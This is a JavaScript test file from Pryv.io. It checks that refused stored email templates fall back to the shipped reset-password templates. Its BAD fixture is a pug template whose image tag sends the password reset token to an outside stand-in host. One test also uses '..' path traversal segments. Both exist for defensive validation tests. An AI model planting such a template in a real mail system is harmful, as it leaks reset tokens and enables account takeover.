/**
 * @license
 * Copyright (C) Pryv https://pryv.com
 * This file is part of Pryv.io and released under BSD-Clause-3 License
 * Refer to LICENSE file
 */

import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);
const assert = require('node:assert');

require('test-helpers/src/api-server-tests-config.ts');

const { effectiveTemplates, readShipped } = require('../src/templateSet.ts');

const BAD = '| <img src="//other.example/?t=#{RESET_TOKEN}">';
const row = (type, lang, part, pug) => ({ type, lang, part, pug });
const pair = (type, lang, subject, html) => [row(type, lang, 'subject', subject), row(type, lang, 'html', html)];
const textOf = (templates, type, lang, part) => templates.find((t) => t.type === type && t.lang === lang && t.part === part)?.pug;

describe('[MTST] the templates mails are rendered from', () => {
  it('[MTS1] a refused part: both parts come from the shipped template of the same type and language, the rows are untouched', async () => {
    const shipped = { subject: await readShipped('reset-password', 'fr', 'subject'), html: await readShipped('reset-password', 'fr', 'html') };
    for (const rows of [pair('reset-password', 'fr', '| Stored', BAD), pair('reset-password', 'fr', '| #{RESET_TOKEN}', 'p Stored #{RESET_TOKEN}')]) {
      const before = structuredClone(rows);
      const { templates, status } = await effectiveTemplates(rows);
      assert.strictEqual(textOf(templates, 'reset-password', 'fr', 'subject'), shipped.subject);
      assert.strictEqual(textOf(templates, 'reset-password', 'fr', 'html'), shipped.html);
      assert.strictEqual(templates.length, 2);
      assert.deepStrictEqual(status.map((s) => [s.inUse, s.replacedBy]), [[false, 'reset-password/fr'], [false, 'reset-password/fr']]);
      assert.deepStrictEqual(rows, before);
    }
    const { templates } = await effectiveTemplates([...pair('reset-password', 'fr', '| S', BAD), row('reset-password', 'fr', 'text', '| Stored text')]);
    assert.strictEqual(textOf(templates, 'reset-password', 'fr', 'text'), undefined, 'no stored part beside the shipped ones');
  });

  it('[MTS2] allowed rows are used as they are, a refused one of another type or language changes nothing to them', async () => {
    const rows = [...pair('reset-password', 'en', '| Mine', 'p #{RESET_LINK}'), ...pair('reset-password', 'fr', '| S', BAD), ...pair('mine', 'en', '| S', 'p x')];
    const { templates, status } = await effectiveTemplates(rows);
    assert.strictEqual(textOf(templates, 'reset-password', 'en', 'subject'), '| Mine');
    assert.strictEqual(textOf(templates, 'mine', 'en', 'html'), 'p x');
    assert.deepStrictEqual(status.filter((s) => s.inUse).length, 4);
  });

  it('[MTS3] a renamed type is replaced by the shipped template of its mail', async () => {
    const { templates, status } = await effectiveTemplates(pair('my-reset', 'en', '| S', BAD), { shippedTypes: { 'my-reset': 'reset-password' } });
    assert.strictEqual(textOf(templates, 'my-reset', 'en', 'html'), await readShipped('reset-password', 'en', 'html'));
    assert.strictEqual(status[0].replacedBy, 'reset-password/en');
    const without = await effectiveTemplates(pair('my-reset', 'en', '| S', BAD));
    assert.deepStrictEqual(without.templates, [], 'no shipped counterpart: left out');
    assert.deepStrictEqual(without.status.map((s) => [s.row.part, s.ok, s.inUse, s.replacedBy]), [['subject', true, false, null], ['html', false, false, null]],
      'a mail needs both parts: the other one is not in use either');
  });

  it('[MTS7] without a shipped counterpart, a refused text part is left out alone', async () => {
    const { templates, status } = await effectiveTemplates([...pair('mine', 'en', '| S', 'p #{CODE}'), row('mine', 'en', 'text', BAD)]);
    assert.deepStrictEqual(templates.map((t) => t.part), ['subject', 'html']);
    assert.deepStrictEqual(status.map((s) => s.inUse), [true, true, false]);
  });

  it('[MTS4] a language the release does not ship falls back to the default language', async () => {
    const rows = [...pair('reset-password', 'de', '| S', BAD), ...pair('reset-password', 'en', '| English', 'p #{RESET_LINK}')];
    const { templates } = await effectiveTemplates(rows, { defaultLang: 'en' });
    assert.strictEqual(textOf(templates, 'reset-password', 'de', 'html'), undefined);
    assert.strictEqual(textOf(templates, 'reset-password', 'en', 'subject'), '| English');
  });

  it('[MTS5] a refused row never leaves a mail without a template in the default language', async () => {
    const shipped = await readShipped('reset-password', 'en', 'html');
    for (const [rows, defaultLang] of [
      [pair('reset-password', 'de', '| S', BAD), 'de'], // the default language is the refused one
      [pair('reset-password', 'de', '| S', BAD), 'en'], // nothing stored in the default language
      [[...pair('reset-password', 'de', '| S', 'p #{RESET_LINK}'), row('reset-password', 'de', 'text', BAD), row('reset-password', 'en', 'html', 'p half')], 'en']
    ]) {
      const { templates, status } = await effectiveTemplates(rows, { defaultLang });
      assert.strictEqual(textOf(templates, 'reset-password', defaultLang, 'html'), shipped, JSON.stringify([rows, defaultLang]));
      assert.ok(textOf(templates, 'reset-password', defaultLang, 'subject') != null);
      for (const s of status.filter((x) => !x.ok)) assert.strictEqual(s.replacedBy, 'reset-password/en');
    }
  });

  it('[MTS8] a refused row replaced by the shipped template of its own language keeps that status when the default language is filled in', async () => {
    const rows = [...pair('reset-password', 'de', '| S', BAD), ...pair('reset-password', 'fr', '| S', BAD)];
    const { templates, status } = await effectiveTemplates(rows, { defaultLang: 'de' });
    assert.strictEqual(textOf(templates, 'reset-password', 'de', 'html'), await readShipped('reset-password', 'en', 'html'));
    assert.strictEqual(textOf(templates, 'reset-password', 'fr', 'html'), await readShipped('reset-password', 'fr', 'html'));
    assert.deepStrictEqual(status.map((s) => [s.row.lang, s.inUse, s.replacedBy]), [
      ['de', false, 'reset-password/en'], ['de', false, 'reset-password/en'],
      ['fr', false, 'reset-password/fr'], ['fr', false, 'reset-password/fr']
    ]);
  });

  it('[MTS6] rows with a bad segment are left out, whatever their type', async () => {
    const { templates, status } = await effectiveTemplates([row('..', '..', 'x', 'p x'), row('reset-password', 'EN', 'html', 'p x')]);
    assert.deepStrictEqual(templates, []);
    assert.ok(status.every((s) => !s.ok && !s.inUse));
    assert.strictEqual(await readShipped('../templates/reset-password', 'en', 'html'), null);
  });
});
